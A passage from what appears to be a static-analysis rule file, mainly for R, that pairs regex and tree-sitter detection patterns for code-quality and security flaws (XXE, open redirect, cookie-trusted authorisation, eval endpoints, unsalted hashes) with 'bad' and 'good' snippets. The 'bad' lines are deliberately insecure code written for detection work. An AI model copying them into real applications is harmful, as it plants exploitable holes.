r re \b(?:shiny::)?addResourcePath\s*\(\s*["'][^"']*["']\s*,\s*["'](?:~|/|\.|/home[^"']*|C:/?)["']
r re \bpr_static\s*\([^,]*,\s*["'](?:~|/|\.)["']
bad: shiny::addResourcePath("files", "~")
good: shiny::addResourcePath("files", system.file("www", package = "app"))

@ unreachable-code
r q (braced_expression (call function: (identifier) @f (#any-of? @f "return" "stop")) . (_) @hit (#not-match? @hit "^#"))
r rc \bif\s*\(\s*FALSE\s*\)
c,cpp q (compound_statement (return_statement) . [(expression_statement) (declaration) (if_statement) (for_statement) (while_statement) (return_statement)] @hit (#not-match? @hit "^[A-Z_][A-Z0-9_]*;?$"))
javascript,typescript q (statement_block (return_statement) . [(expression_statement) (lexical_declaration) (variable_declaration) (if_statement) (for_statement) (while_statement) (return_statement)] @hit)
java q (block (return_statement) . (expression_statement) @hit)
python rc (?m)^(\s+)return\b[^\n]*\n\1(?!return|def|class|elif|else|except|finally)\w
bad: f <- function(x) { return(x); log(x) }
good: f <- function(x) { log(x) }

@ dead-store precision=low profile=quality
r rc \{\s*(\w+)\s*<-[^;\n]*[;\n]\s*(?:(?!\b\1\b)[^;\n}])*\s*\}
bad: f <- function(x) { y <- x * 2; x + 1 }
good: f <- function(x) { y <- x * 2; y + 1 }

@ unverified-cookie-auth also=CWE-642
r rc \bif\s*\([^)]*\b(?:req\$cookies\$\w+|req\$HTTP_COOKIE|session\$request\$HTTP_COOKIE)
python rc \bif\b[^:]*\brequest\.cookies
javascript,typescript rc \bif\s*\([^)]*\breq\.cookies\.
php rc \bif\s*\([^)]*\$_COOKIE\b
java rc \bif\s*\([^)]*getCookies\s*\(
bad: if (identical(req$cookies$role, "admin")) admin_view()
good: if (identical(session_role(req), "admin")) admin_view()

@ always-false-condition
r rc \b(?:length|nchar|NROW|NCOL|nrow|ncol)\s*\([^()]*\)\s*<\s*0\b
r rc \b\w+\s*==\s*NA\b
r rc \bis\.null\s*\(\s*(\w+)\s*\)\s*&&\s*!\s*is\.null\s*\(\s*\1\s*\)
c,cpp,java,javascript,typescript rc \b(\w+)\s*==\s*(\d+)\s*&&\s*\1\s*==\s*(?!\2\b)\d+
bad: if (length(x) < 0) stop("empty")
good: if (length(x) == 0) stop("empty")

@ always-true-condition
r,c,cpp,java,javascript,typescript,python re \b(\w+)\s*!=\s*(["'][^"']*["']|\d+)\s*(?:\|\||\bor\b)\s*\1\s*!=\s*(?!\2)(["'][^"']*["']|\d+)
r rc \b(?:length|nchar|NROW|nrow)\s*\([^()]*\)\s*>=\s*0\b
bad: if (type != "a" || type != "b") stop("bad")
good: if (type != "a" && type != "b") stop("bad")

@ return-in-finally
r rc \btryCatch\s*\((?:[^()]|\((?:[^()]|\([^()]*\))*\))*\bfinally\s*=\s*\{?\s*return\s*\(
r rc \bon\.exit\s*\(\s*return\s*\(
java,javascript,typescript,csharp rc \bfinally\s*\{[^{}]*\b(?:return|throw|break)\b
python rc (?m)^(\s*)finally\s*:\s*\n(?:\1\s+[^\n]*\n)*?\1\s+(?:return|break|continue)\b
bad: tryCatch(run(), finally = return(NULL))
good: tryCatch(run(), finally = close(con))

@ secret-in-query-string
r re \bquery\s*=\s*list\s*\([^)]*\b(?:api_?key|key|token|password|secret|access_token)\s*=
python re \brequests\.get\s*\([^)]*\bparams\s*=\s*\{[^}]*["'](?:api_?key|key|token|password|secret|access_token)["']
javascript,typescript re [?&](?:api_?key|token|password|secret|access_token)=\$\{
bad: httr::GET(u, query = list(api_key = key))
good: httr::GET(u, httr::add_headers(`X-Api-Key` = key))

@ open-redirect lang=r
r rc \bres\$setHeader\s*\(\s*"\s*"\s*,\s*(?:req|request|input)\$ && setHeader\s*\(\s*["']Location
python rc \bredirect\s*\(\s*request\.(?:args|form|values)
javascript,typescript rc \bres\.redirect\s*\(\s*req\.(?:query|body|params)
php rc \bheader\s*\(\s*["']Location:\s*["']\s*\.\s*\$_(?:GET|POST|REQUEST)
java rc \.sendRedirect\s*\(\s*request\.getParameter\s*\(
bad: res$setHeader("Location", req$args$to)
good: res$setHeader("Location", if (req$args$to %in% allowed) req$args$to else "/")

@ client-side-only-enforcement precision=low
r rc \bshinyjs::(?:disable|hide)\s*\(\s*"\s*"\s*\) && observeEvent\s*\(\s*input\$\w+\s*,\s*(?:\{\s*)?(?:dbExecute|unlink|file\.remove)
bad: shinyjs::disable("delete")¶observeEvent(input$delete, dbExecute(con, q))
good: shinyjs::disable("delete")¶observeEvent(input$delete, { req(is_admin(session)); dbExecute(con, q) })

@ tainted-loop-bound
r rc (?s)\b(\w+)\s*<-\s*as\.(?:integer|numeric)\s*\(\s*(?:input|req|request)\$[^\n]*\n?[^\n]*\bfor\s*\([^)]*\bseq_len\s*\(\s*\1\s*\) !! \bmin\s*\(|stopifnot
c,cpp rc \bfor\s*\([^;]*;[^;]*<\s*atoi\s*\(\s*(?:argv|getenv)
python rc \bfor\s+\w+\s+in\s+range\s*\(\s*int\s*\(\s*request\.
bad: n <- as.integer(req$args$n); for (i in seq_len(n)) work(i)
good: n <- min(as.integer(req$args$n), 100L); for (i in seq_len(n)) work(i)

@ xxe also=CWE-827
r re \b(?:xml2::)?read_(?:xml|html)\s*\([^)]*\boptions\s*=[^)]*["'](?:NOENT|DTDLOAD)["']
r rc \b(?:XML::)?xml(?:Tree)?Parse\s*\([^)]*\breplaceEntities\s*=\s*TRUE
python rc \bXMLParser\s*\([^)]*\bresolve_entities\s*=\s*True
java rc \bDocumentBuilderFactory\.newInstance\s*\(\s*\) !! disallow-doctype-decl|FEATURE_SECURE_PROCESSING|setExpandEntityReferences\s*\(\s*false
php rc \blibxml_disable_entity_loader\s*\(\s*false|LIBXML_NOENT
c,cpp rc \bXML_PARSE_(?:NOENT|DTDLOAD)\b
bad: xml2::read_xml(body, options = c("NOENT", "DTDLOAD"))
good: xml2::read_xml(body)

@ cookie-without-secure
r rc \bres\$setCookie\s*\((?![^)]*\bsecure\s*=\s*TRUE)[^)]*\)
python rc \.set_cookie\s*\((?![^)]*\bsecure\s*=\s*True)[^)]*\)
python rc \b(?:SESSION_COOKIE_SECURE|CSRF_COOKIE_SECURE)\s*=\s*False
javascript,typescript rc \bres\.cookie\s*\((?![^)]*\bsecure\s*:\s*true)[^)]*\)
php rc \bsetcookie\s*\([^,)]*,[^,)]*\)
java rc \bnew\s+Cookie\s*\( !! setSecure\s*\(\s*true
bad: res$setCookie("sid", id, http = TRUE)
good: res$setCookie("sid", id, http = TRUE, secure = TRUE)

@ password-change-no-old-password precision=low
r re \bdbExecute\s*\([^,]*,\s*["']UPDATE\s+\w+\s+SET\s+\w*(?i:pw|pass)\w*\s*= !! (?i:old_?pw|current_?pass|old_?pass|verify)
python re \.execute\s*\(\s*["']UPDATE\s+\w+\s+SET\s+\w*(?i:pw|pass)\w*\s*= !! (?i:old_?pw|current_?pass|old_?pass|check_password)
bad: dbExecute(con, "UPDATE users SET pw_hash = ? WHERE id = ?", list(h(new_pw), uid))
good: stopifnot(sodium::password_verify(stored, old_pw)); dbExecute(con, "UPDATE users SET pw_hash = ? WHERE id = ?", list(h(new_pw), uid))

@ fail-open-handler
r rc \btryCatch\s*\([^)]*\b\w*(?i:verify|auth|check|valid|permit)\w*\s*\((?:[^()]|\([^()]*\))*\)\s*,\s*error\s*=\s*function\s*\(\s*\w*\s*\)\s*TRUE\b
python rc (?m)^\s*except\b[^\n]*:\s*\n\s+return\s+True\b
javascript,typescript,java rc \bcatch\s*\([^)]*\)\s*\{\s*return\s+true\s*;
bad: ok <- tryCatch(openssl::signature_verify(d, s, pk), error = function(e) TRUE)
good: ok <- tryCatch(openssl::signature_verify(d, s, pk), error = function(e) FALSE)

@ complex-security-function precision=low
r rc (?s)\b\w*(?i:auth|verify|sanitize|escape|crypt|sign|perm|access)\w*\s*<-\s*function\s*\([^)]*\)\s*\{(?:[^{}]*\bif\s*\(){15,}
bad: check_access <- function(u, r) { if (a) 1; if (b) 2; if (c) 3; if (d) 4; if (e) 5; if (f) 6; if (g) 7; if (h) 8; if (i) 9; if (j) 10; if (k) 11; if (l) 12; if (m) 13; if (n) 14; if (o) 15; if (p) 16 }
good: check_access <- function(u, r) r %in% roles_of(u)

@ inconsistent-route-auth precision=low
r raw (?s)#\*\s*@filter\s+auth.*#\*\s*@preempt\s+auth[^\n]*\n#\*\s*@(?:post|put|delete)\b
r raw (?m)^#\*\s*@(?:post|put|delete)\s+\S+\s*\n(?!#\*\s*@(?:filter|preempt))[^#] && #\*\s*@(?:get|post|put|delete)[^\n]*\n#\*\s*@filter\s+auth
bad: #* @get /edit¶#* @filter auth¶function() edit()¶#* @post /delete¶function() delete()
good: #* @get /edit¶#* @filter auth¶function() edit()¶#* @post /delete¶#* @filter auth¶function() delete()

@ idor-user-key precision=low
r re \bdbGetQuery\s*\([^\n]*WHERE\s+id\s*=\s*\?["'][^\n]*\blist\s*\(\s*(?:req|request|input)\$ !! (?i:owner|user_?id|session)
python re \.get\s*\(\s*(?:id\s*=\s*)?request\.(?:args|view_args)\[ !! current_user
bad: dbGetQuery(con, "SELECT * FROM docs WHERE id = ?", list(req$args$id))
good: dbGetQuery(con, "SELECT * FROM docs WHERE id = ? AND owner = ?", list(req$args$id, req$user))

@ weak-password-reset
r rc \b\w*(?i:token|reset|code)\w*\s*<-\s*paste0?\s*\(\s*sample\s*\(
python rc \b\w*(?i:token|reset)\w*\s*=[^\n]*\brandom\.(?:random|randint|choice)\b
javascript,typescript rc \b\w*(?i:token|reset)\w*\s*=[^\n;]*\bMath\.random\s*\(
php rc \$\w*(?i:token|reset)\w*\s*=[^;]*\b(?:rand|mt_rand)\s*\(
bad: token <- paste(sample(letters, 8), collapse = "")
good: token <- paste(openssl::rand_bytes(32), collapse = "")

@ tainted-file-name
sink: base::file.create:1
sink: base::writeLines:con
sink: base::saveRDS:2,file
sink: base::dir.create:1
sink: base::file:1
r rc \bwriteLines\s*\([^)]*,\s*file\.path\s*\([^)]*(?:input|req|request)\$ !! basename\s*\(
bad: writeLines(x, file.path(dir, input$name))
good: writeLines(x, file.path(dir, paste0(openssl::rand_bytes(8), ".txt")))

@ xpath-injection
sink: xml2::xml_find_all:2,xpath
sink: xml2::xml_find_first:2,xpath
sink: xml2::xml_find_lgl:2
sink: XML::getNodeSet:2
sink: XML::xpathApply:2
sink: XML::xpathSApply:2
python rc \.xpath\s*\(\s*(?:f["']|["'][^"']*["']\s*[+%])[^)]*request\.
java rc \.(?:evaluate|compile)\s*\(\s*"\s*"\s*\+\s*request\.getParameter
bad: xml_find_all(doc, paste0("//user[name='", req$args$u, "']"))
good: xml_find_all(doc, "//user")

@ header-script-injection
r rc \b(?:htmltools::)?HTML\s*\([^)]*(?:req|request|session\$request)\$HTTP_\w+
php rc \becho\b[^;]*\$_SERVER\s*\[\s*["']HTTP_
python rc \bMarkup\s*\([^)]*request\.headers
bad: HTML(paste0("<p>You came from ", req$HTTP_REFERER, "</p>"))
good: tags$p("You came from ", req$HTTP_REFERER)

@ permanent-account-lockout lang=json
json re "permanentLockout"\s*:\s*true
python re \bAXES_COOLOFF_TIME\s*=\s*None
bad: {"permanentLockout": true, "failureFactor": 3}
good: {"permanentLockout": false, "failureFactor": 10}

@ upload-trusts-extension
r rc \bif\s*\(\s*(?:tools::)?file_ext\s*\(\s*input\$\w+\$name\s*\)
r rc \binput\$\w+\$type\s*==
python rc \bif\b[^:]*\.filename\.endswith\s*\(
python rc \bif\b[^:]*\.content_type\s*==
bad: if (tools::file_ext(input$f$name) == "rds") readRDS(input$f$datapath)
good: x <- tryCatch(read.csv(input$f$datapath), error = function(e) NULL)

@ unauthenticated-encryption
r rc \b(?:openssl::)?aes_c(?:bc|tr)_encrypt\s*\( !! \bhmac\b|sha256\s*\([^)]*key\s*=|aes_gcm
python rc \bAES\.new\s*\([^)]*\bMODE_(?:CBC|CTR)\b !! \bhmac\b|HMAC
javascript,typescript re \bcreateCipheriv\s*\(\s*["']aes-\d+-(?:cbc|ctr)["'] !! createHmac
bad: ct <- openssl::aes_cbc_encrypt(serialize(state, NULL), key)
good: ct <- openssl::aes_gcm_encrypt(serialize(state, NULL), key)

@ state-change-on-get
r raw (?m)^#\*\s*@get\b[^\n]*\n(?:#[^\n]*\n)*\s*function\s*\([^)]*\)[^\n]*\b(?:dbExecute|file\.remove|unlink|writeLines|saveRDS)\b
python re @\w+\.(?:get|route)\s*\(\s*["'][^"']*["']\s*\)\s*\n\s*def\s+\w+\s*\([^)]*\)\s*:\s*\n[^\n]*\b(?:\.delete\s*\(|DELETE\s+FROM|\.save\s*\()
javascript,typescript re \bapp\.get\s*\([^,]*,\s*(?:async\s*)?\([^)]*\)\s*=>[^\n]*\b(?:\.delete\s*\(|\.destroy\s*\(|DELETE\s+FROM)
bad: #* @get /delete¶function(id) dbExecute(con, "DELETE FROM t WHERE id = ?", list(id))
good: #* @post /delete¶function(id) dbExecute(con, "DELETE FROM t WHERE id = ?", list(id))

@ homemade-obfuscation
r rc \b\w*(?i:encrypt|obfuscate|protect)\w*\s*<-\s*function\s*\([^)]*\)\s*\{?\s*(?:chartr|bitwXor|rev|base64enc::base64encode)\s*\(
c,cpp rc \bfor\s*\([^)]*\)\s*\w+\s*\[\s*\w+\s*\]\s*\^=\s*(?:0x[0-9a-fA-F]+|\d+)\s*;
bad: encrypt <- function(x) chartr("abcdefghijklm", "nopqrstuvwxyz", x)
good: encrypt <- function(x, key) sodium::data_encrypt(charToRaw(x), key)

@ server-binds-all-interfaces also=CWE-1327
r re \b(?:runApp|pr_run|run|startServer|runGadget)\s*\([^)]*["']0\.0\.0\.0["']
python re \.run\s*\([^)]*host\s*=\s*["']0\.0\.0\.0["']
c,cpp rc \bINADDR_ANY\b
yaml re (?m)^\s*-\s*["']?0\.0\.0\.0:\d+:\d+
bad: plumber::pr_run(pr, host = "0.0.0.0", port = 8000)
good: plumber::pr_run(pr, host = "127.0.0.1", port = 8000)

@ tainted-sphere-definition
sink: base::.libPaths:1
sink: base::setwd:1
sink: base::Sys.setenv:PATH,R_LIBS,R_LIBS_USER,LD_LIBRARY_PATH,LD_PRELOAD
r rc \boptions\s*\(\s*repos\s*=\s*(?:Sys\.getenv|input\$|req\$)
python rc \bsys\.path\.insert\s*\([^)]*\b(?:os\.environ|os\.getenv|request\.)
bad: .libPaths(c(Sys.getenv("PLUGIN_LIB"), .libPaths()))
good: .libPaths(c(tools::R_user_dir("app", "data"), .libPaths()))

@ unbounded-recursion precision=low
r rc \b(\w+)\s*<-\s*function\s*\(\s*(\w+)\s*\)\s*(?:\{\s*)?if\s*\(\s*is\.list\s*\(\s*\2\s*\)\s*\)\s*lapply\s*\(\s*\2\s*,\s*\1\s*\) !! depth
python rc (?s)\bdef\s+(\w+)\s*\((\w+)\)\s*:\s*\n(?:(?!\ndef ).)*?\bfor\b[^\n]*\n[^\n]*\b\1\s*\( !! depth
bad: walk <- function(x) if (is.list(x)) lapply(x, walk) else x
good: walk <- function(x, depth = 0) { if (depth > 100) stop("too deep"); if (is.list(x)) lapply(x, walk, depth = depth + 1) else x }

@ doc-code-mismatch precision=low profile=quality
r raw (?s)#'\s*@param\s+(\w+)\b[^\n]*\n(?:#'[^\n]*\n)*\s*\w+\s*<-\s*function\s*\((?:(?!\b\1\b)[^)])*\)
bad: #' @param na.rm Remove NA.¶f <- function(x) sum(x)
good: #' @param na.rm Remove NA.¶f <- function(x, na.rm = FALSE) sum(x, na.rm = na.rm)

@ copy-then-chmod
r rc \bfile\.copy\s*\(\s*\w+\s*,\s*(\w+)\s*\)\s*;?\s*\n?\s*Sys\.chmod\s*\(\s*\1\b
python rc \bshutil\.copy(?:file)?\s*\(\s*\w+\s*,\s*(\w+)\s*\)\s*;?\s*\n?\s*os\.chmod\s*\(\s*\1\b
bash rc (?m)^\s*cp\s+\S+\s+(\S+)\s*\n\s*chmod\s+[0-7]+\s+\1\b
bad: file.copy(key, dst); Sys.chmod(dst, "0600")
good: old <- Sys.umask("077"); on.exit(Sys.umask(old)); file.copy(key, dst)

@ denylist-xss-filter
r re \b(?:htmltools::)?HTML\s*\(\s*(?:g?sub|str_replace(?:_all)?)\s*\(\s*["'][^"']*(?i:script|javascript:|onerror|onload|<iframe)
python re \bMarkup\s*\(\s*re\.sub\s*\(\s*r?["'][^"']*(?i:script|onerror)
javascript,typescript re \.innerHTML\s*=\s*\w+\.replace\s*\(\s*/[^/]*(?i:script|onerror)
bad: HTML(gsub("<script>", "", input$msg))
good: htmltools::htmlEscape(input$msg)

@ validate-before-canonicalize
r rc \bstopifnot\s*\(\s*startsWith\s*\(\s*(\w+)\s*,[^)]*\)\s*\)\s*;?\s*\n?\s*\1\s*<-\s*normalizePath\s*\(\s*\1\b
python rc \bassert\s+(\w+)\.startswith\s*\([^)]*\)\s*\n\s*\1\s*=\s*os\.path\.realpath\s*\(\s*\1\b
bad: stopifnot(startsWith(p, base)); p <- normalizePath(p)
good: p <- normalizePath(p); stopifnot(startsWith(p, base))

@ exposed-dangerous-endpoint
r raw (?m)^#\*\s*@(?:get|post|put|delete)\b[^\n]*\n(?:#[^\n]*\n)*\s*function\s*\(([^)]*)\)[^\n]*\b(?:eval|system|system2|source|file\.remove|Sys\.setenv)\s*\(
python re @\w+\.(?:get|post|route)\s*\([^\n]*\n\s*def\s+\w+\s*\([^)]*\)\s*:\s*\n[^\n]*\b(?:eval|exec|os\.system)\s*\(
bad: #* @post /run¶function(code) eval(parse(text = code))
good: #* @post /run¶function(model) run_model(match.arg(model, c("lm", "glm")))

@ unchecked-return-value profile=quality
r rc (?m)^\s*download\.file\s*\([^\n]*\)\s*;?\s*$
r rc (?m)^\s*(?:system|system2)\s*\([^\n]*\)\s*;?\s*$
r rc (?m)^\s*\w+\s*<-\s*try\s*\([^\n]*silent\s*=\s*TRUE[^\n]*$ !! inherits\s*\([^)]*try-error
bad: download.file(u, f); x <- readRDS(f)
good: if (download.file(u, f) != 0) stop("download failed"); x <- readRDS(f)

@ verbose-error-page
r rc \bpr_set_debug\s*\([^)]*\bTRUE\b
r rc \boptions\s*\(\s*plumber\.debug\s*=\s*TRUE
python rc (?m)^DEBUG\s*=\s*True\b
bad: plumber::pr_set_debug(pr, TRUE)
good: plumber::pr_set_debug(pr, FALSE)

@ weak-protocol-negotiation lang=nginx
nginx re (?m)^\s*ssl_protocols\b[^;]*\b(?:SSLv2|SSLv3|TLSv1|TLSv1\.1)(?![.\d])
apache re (?mi)^\s*SSLProtocol\b[^\n]*(?:\+|\s)(?:SSLv3|TLSv1|TLSv1\.1)\b(?![.\d])
r rc \bsslversion\s*=\s*(?:[1-5]|[1-5]L)\b
c,cpp rc \bCURL_SSLVERSION_(?:TLSv1_0|TLSv1_1|SSLv3|SSLv2)\b|\b(?:SSLv3|TLSv1|TLSv1_1)_method\s*\(
python rc \bssl\.PROTOCOL_(?:SSLv3|TLSv1|TLSv1_1)\b
javascript,typescript re \bsecureProtocol\s*:\s*["'](?:SSLv3|TLSv1|TLSv1_1)_method["']
bad: ssl_protocols TLSv1 TLSv1.1 TLSv1.2;
good: ssl_protocols TLSv1.2 TLSv1.3;

@ unsalted-password-hash also=CWE-916
r rc \b(?:digest::digest|digest|openssl::(?:sha256|sha512|sha1|md5)|sha256|sha512|md5|rlang::hash)\s*\(\s*[\w$]*(?i:password|passwd|pw|passphrase|pin)\w*\b(?![^)]*\bkey\s*=)
python rc \bhashlib\.(?:sha\d+|md5)\s*\(\s*\w*(?i:password|passwd|pw)\w*
javascript,typescript rc \bcreateHash\s*\([^)]*\)\s*\.update\s*\(\s*\w*(?i:password|passwd|pw)\w*
php rc \b(?:md5|sha1|hash)\s*\(\s*(?:'\s*'\s*,\s*)?\$\w*(?i:password|passwd|pw)\w*
java rc \bMessageDigest\b[^;]*;[^;]*\.digest\s*\(\s*\w*(?i:password|pw)\w*
bad: stored <- openssl::sha256(input$password)
good: stored <- sodium::password_store(input$password)

@ predictable-salt
r re \bsalt\s*=\s*(?:charToRaw\s*\(\s*)?["']
python re \b(?:pbkdf2_hmac|scrypt)\s*\([^)]*\bsalt\s*=\s*b?["']
python re \bpbkdf2_hmac\s*\(\s*["'][^"']*["']\s*,\s*\w+\s*,\s*b["']
javascript,typescript re \bpbkdf2(?:Sync)?\s*\(\s*\w+\s*,\s*["']
bad: sodium::scrypt(charToRaw(pw), salt = charToRaw("static-salt-123"))
good: sodium::scrypt(charToRaw(pw), salt = sodium::random(32))

@ unbounded-allocation
sink: base::numeric:1,length
sink: base::character:1,length
sink: base::raw:1
sink: base::replicate:1
c,cpp rc \b(?:malloc|calloc|allocVector|R_alloc)\s*\([^;]*\batoi\s*\(
nginx re (?m)^\s*client_max_body_size\s+0\s*;
bad: x <- numeric(as.integer(req$args$n))
good: x <- numeric(100)

@ resource-leak also=CWE-1091
r rc (?m)^\s*(\w+)\s*<-\s*(?:file|url|gzfile|pipe|socketConnection|DBI::dbConnect|dbConnect)\s*\( !! \b(?:close|dbDisconnect)\s*\(
c,cpp rc \b\w+\s*=\s*(?:fopen|socket|opendir)\s*\( !! \b(?:fclose|close|closedir)\s*\(
python rc (?m)^\s*\w+\s*=\s*(?:open|socket\.socket)\s*\( !! \.close\s*\(|\bwith\b
bad: con <- file(p, "r"); x <- readLines(con)
good: con <- file(p, "r"); on.exit(close(con)); x <- readLines(con)

@ unbounded-handle-allocation precision=low
r rc \bfor\s*\(\s*\w+\s+in\s+(?:input|req|request)\$[^)]*\)\s*\{?[^}\n]*\b(?:file|url|socketConnection|gzfile)\s*\( !! stopifnot\s*\(\s*length
python rc (?m)^\s*for\s+\w+\s+in\s+request\.[^\n]*:\s*\n\s+[^\n]*\bopen\s*\(
systemd re (?m)^\s*LimitNOFILE\s*=\s*infinity
bad: for (f in req$body$files) cons[[f]] <- file(f, "r")
good: stopifnot(length(req$body$files) <= 20); for (f in req$body$files) { con <- file(f, "r"); x[[f]] <- readLines(con); close(con) }

@ xml-entity-expansion
r re \b(?:xml2::)?read_(?:xml|html)\s*\([^)]*\boptions\s*=[^)]*["'](?:NOENT|HUGE)["']
c,cpp rc \bXML_PARSE_(?:NOENT|HUGE)\b|\bxmlSubstituteEntitiesDefault\s*\(\s*1\s*\)
python rc \bxml\.(?:etree|dom\.minidom|sax)\b[^\n]*\b(?:fromstring|parseString|parse)\s*\( !! defusedxml
bad: xml2::read_xml(req$body, options = "NOENT")
good: xml2::read_xml(req$body)

@ unlogged-security-failure precision=low
r rc \btryCatch\s*\(\s*\w*(?i:auth|verify|login|check)\w*\s*\([^)]*\)\s*,\s*error\s*=\s*function\s*\(\s*\w*\s*\)\s*NULL\s*\)
python rc (?m)^\s*except[^\n]*:\s*\n\s+pass\b
javascript,typescript,java rc \bcatch\s*\([^)]*\)\s*\{\s*\}
bad: tryCatch(auth(x), error = function(e) NULL)
good: tryCatch(auth(x), error = function(e) { logger::log_warn("auth failed: {conditionMessage(e)}"); NULL })

@ log-bulk-request
r rc \b(?:message|cat|print|str|log_\w+|flog\.\w+)\s*\([^)]*\b(?:jsonlite::toJSON\s*\(\s*)?(?:req\$(?:body|postBody|args)|reactiveValuesToList\s*\(\s*input\s*\)|req)\s*\)
python rc \b(?:logging|logger)\.\w+\s*\([^)]*\brequest\.(?:json|form|values|get_json\s*\(\s*\))\s*\)
javascript,typescript rc \bconsole\.\w+\s*\([^)]*\breq\.(?:body|query)\s*\)
bad: logger::log_info(jsonlite::toJSON(req$body))
good: logger::log_info("request for {req$PATH_INFO}")

@ cookie-security-decision also=CWE-807
r rc \bif\s*\([^)]*\b(?:req|request)\$(?:cookies\$\w+|HTTP_X_\w+)\s*==
python rc \bif\b[^:]*request\.(?:COOKIES|cookies)\s*(?:\[|\.get)
php rc \bif\s*\([^)]*\$_COOKIE\s*\[[^\]]*\]\s*==
javascript,typescript rc \bif\s*\([^)]*req\.cookies\.\w+\s*===?
bad: if (req$cookies$role == "admin") delete_all()
good: if (identical(verified_role(req), "admin")) delete_all()

@ blacklist-filtering
r re \bgsub\s*\(\s*["'](?:\.\./|<script>|;|'|")["']\s*,\s*["']["']\s*,\s*(?:input|req|request)\$
python re \.replace\s*\(\s*["'](?:\.\./|<script>|;)["']\s*,\s*["']["']\s*\)
php re \bpreg_replace\s*\(\s*["'][^"']*(?:\.\./|script)[^"']*["']\s*,\s*["']["']\s*,\s*\$_(?:GET|POST|REQUEST)
bad: p <- gsub("../", "", input$p, fixed = TRUE); readLines(p)
good: p <- file.path(base, basename(input$p)); readLines(p)

@ aggregate-incomplete-instance-filtering
r re \bsub\s*\(\s*(?:"[^"]*"|'[^']*')\s*,\s*["']["']\s*,\s*(?:input|req|request)\$
bad: q <- sub("'", "", input$q)
good: q <- DBI::dbQuoteString(con, input$q)

@ single-replace-sanitizer lang=javascript
python re \.replace\s*\(\s*["'][<>&'"]["']\s*,\s*["'][^"']*["']\s*(?:,\s*1\s*)?\)
javascript,typescript re \.replace\s*\(\s*["'][<>&'"]["']\s*,
r re \b(?:sub|stringr::str_replace|str_replace|str_remove)\s*\(\s*(?:\w+\s*,\s*)?["'][<>&'"]["']\s*,
bad: s.replace("<", "&lt;")
good: s.replaceAll("<", "&lt;")

@ partial-position-filter
r rc \bif\s*\(\s*startsWith\s*\(\s*(\w+)\s*,[^)]*\)\s*\)\s*(?:httr::)?(?:GET|POST|download\.file|url)\s*\(\s*\1\b
python rc \bif\s+(\w+)\.startswith\s*\([^)]*\)\s*:\s*\n?\s*requests\.\w+\s*\(\s*\1\b
bad: if (startsWith(u, "https://good.example")) GET(u)
good: if (identical(curl::curl_parse_url(u)$host, "good.example")) GET(u)

@ marker-relative-filter precision=low
r rc \bif\s*\(\s*tools::file_ext\s*\(\s*(\w+)\s*\)\s*==[^)]*\)\s*file\.copy\s*\(\s*\1\b
bad: if (tools::file_ext(f) == "png") file.copy(f, www)
good: if (identical(tolower(tools::file_ext(f)), "png") && is_png(f)) file.copy(f, file.path(www, paste0(id, ".png")))

@ fixed-position-filter precision=low
r rc \bif\s*\(\s*substr\s*\(\s*(\w+)\s*,\s*1\s*,\s*1\s*\)\s*==[^)]*\)\s*stop\s*\([^)]*\)\s*;?\s*\n?\s*(?:readLines|file|source|readRDS)\s*\(\s*\1\b
c,cpp rc \bif\s*\(\s*(\w+)\s*\[\s*0\s*\]\s*==[^)]*\)\s*return[^;]*;\s*\w*\s*=?\s*f?open\s*\(\s*\1\b
bad: if (substr(p, 1, 1) == "/") stop(); readLines(p)
good: p <- normalizePath(file.path(base, p)); if (!startsWith(p, base)) stop(); readLines(p)

@ missing-rate-limit precision=low
r raw (?m)^#\*\s*@post\s+/(?:login|otp|reset|redeem|signin)\b !! (?i:rate|throttle|attempt)
python re @\w+\.(?:post|route)\s*\(\s*["']/(?:login|otp|reset|redeem|signin)["'] !! (?i:limiter|ratelimit|throttle)
nginx re (?s)location\s+/(?:login|otp|reset)\b[^}]*\} !! limit_req
bad: #* @post /login¶function(user, pw) check(user, pw)
good: #* @filter ratelimit¶function(req) { throttle(req); plumber::forward() }¶#* @post /login¶function(user, pw) check(user, pw)

@ weak-captcha precision=low
r rc \btags\$input\s*\([^)]*type\s*=\s*"\s*"[^)]*\bvalue\s*=\s*\w*(?i:answer|captcha)\w*
r re \btags\$input\s*\([^)]*type\s*=\s*["']hidden["'][^)]*\bvalue\s*=\s*\w*(?i:answer|captcha)
html re <input[^>]*type\s*=\s*["']hidden["'][^>]*name\s*=\s*["']\w*(?i:captcha|cap|answer)\w*["']
bad: tags$input(type = "hidden", name = "cap", value = answer)
good: session$userData$captcha <- answer

@ untrusted-code-inclusion
r rc \bsource\s*\(\s*(?:input|req|request)\$
r rc \b(?:remotes|devtools)::install_github\s*\(\s*"\s*"\s*\) && install_github\s*\(\s*["'][^@"']+["']\s*\)
c,cpp rc \bdlopen\s*\(\s*(?!")\w
python rc \b(?:importlib\.import_module|__import__)\s*\(\s*request\.
yaml re (?m)^\s*-?\s*uses:\s*[\w.-]+/[\w.-]+@(?!(?:[0-9a-f]{40})\b)[\w.-]+
bad: source(input$script)
good: source(system.file("scripts", "setup.R", package = "app"))

@ infinite-loop
r rc \bwhile\s*\(\s*(\w+)\s*<\s*\w+\s*\)\s*\{(?:(?!\b\1\s*(?:<-|=)|\bbreak\b|\breturn\b|\bstop\b)[^{}])*\}
r rc \brepeat\s*\{(?:(?!\bbreak\b|\breturn\b|\bstop\b)[^{}])*\}
c,cpp,java,javascript,typescript rc \bwhile\s*\(\s*(\w+)\s*<\s*\w+\s*\)\s*\{(?:(?!\b\1\b|\bbreak\b|\breturn\b)[^{}])*\}
c,cpp rc \bfor\s*\(\s*;\s*;\s*\)\s*\{(?:(?!\bbreak\b|\breturn\b|\bgoto\b|\bexit\b)[^{}])*\}
bad: while (i < n) { x <- x + 1 }
good: while (i < n) { x <- x + 1; i <- i + 1 }

@ pass-the-hash-compare
r rc \b(?:identical|all\.equal)\s*\(\s*(?:req|input|request)\$[\w$]*(?i:hash)\w*\s*,\s*[\w$]*(?i:hash)
r rc (?:req|input|request)\$[\w$]*(?i:hash)\w*\s*==\s*[\w$]*(?i:hash)
python rc \brequest\.\w+(?:\[|\.get\()\s*["']\w*hash\w*["']\s*\)?\]?\s*==
bad: ok <- identical(req$body$pwhash, user$pwhash)
good: ok <- sodium::password_verify(user$pwhash, req$body$password)

@ missing-uniqueness-guard precision=low lang=sql
sql re (?is)CREATE\s+TABLE\s+\w*(?:vote|redemption|claim|coupon)\w*\s*\((?:(?!UNIQUE|PRIMARY\s+KEY).)*?\)\s*;
bad: CREATE TABLE votes (user_id INT, poll_id INT);
good: CREATE TABLE votes (user_id INT, poll_id INT, UNIQUE (user_id, poll_id));

@ wrong-context-encoding
